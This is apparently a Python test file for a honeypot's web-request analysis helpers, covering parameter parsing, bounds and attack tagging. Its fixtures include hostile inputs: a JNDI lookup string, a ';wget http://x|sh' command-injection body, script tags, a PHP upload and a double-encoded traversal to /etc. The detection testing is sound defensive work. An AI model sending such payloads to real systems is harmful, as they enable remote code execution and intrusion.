"""Web analysis helpers must stay bounded and never fail on hostile input."""
import base64
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "admin"))

from hpadmin import webanalysis as wa  # noqa: E402


def test_query_params_raw_and_decoded():
    ps = wa.query_params("a=%3Cscript%3E&b&c=1+2")
    assert ps[0]["value"] == "<script>" and ps[0]["value_raw"] == "%3Cscript%3E"
    assert ps[1]["has_value"] is False and ps[2]["value"] == "1 2"


def test_query_params_bounded():
    assert len(wa.query_params("&".join(f"k{i}=v" for i in range(10000)))) <= wa.MAX_PARAMS


def test_body_formats():
    assert wa.body_params(b"u=a&p=%27", "application/x-www-form-urlencoded")[1][1]["value"] == "'"
    fmt, ps = wa.body_params(b'{"a":{"b":[1,"x"]}}', "application/json")
    assert fmt == "json" and [p["name"] for p in ps] == ["a.b[0]", "a.b[1]"]
    deep = b"[" * 5000 + b"]" * 5000
    assert wa.body_params(deep, "application/json")[0] in ("json", "raw", "form")
    mp = b'--XX\r\nContent-Disposition: form-data; name="f"; filename="<b>.php"\r\n\r\n<?php ?>\r\n--XX--\r\n'
    fmt, ps = wa.body_params(mp, "multipart/form-data; boundary=XX")
    assert fmt == "multipart" and ps[0]["filename"] == "<b>.php" and ps[0]["value"] == "<?php ?>"


def test_tags():
    ev = {"target": "/a?x=${jndi:ldap://e/a}", "headers": [["User-Agent", "zgrab/0.x"]],
          "body_b64": base64.b64encode(b"cmd=;wget http://x|sh").decode(), "body_len": 20}
    t = wa.compute_tags(ev)
    assert {"jndi", "scanner_ua", "cmd_injection", "post_body"} <= set(t)


def test_double_decode_and_phases():
    assert wa.path_info("/%252e%252e/etc")["double_decoded"] == "/../etc"
    from datetime import datetime, timedelta, timezone
    t0 = datetime(2026, 1, 1, tzinfo=timezone.utc)
    items = [{"dt": t0 + timedelta(seconds=s), "path": "/", "tags": []} for s in (0, 1, 2, 4000, 4001)]
    prev = None
    for it in items:
        it["delta"] = (it["dt"] - prev).total_seconds() if prev else None
        prev = it["dt"]
    ph = wa.split_phases(items, 1800)
    assert [p["count"] for p in ph] == [3, 2]
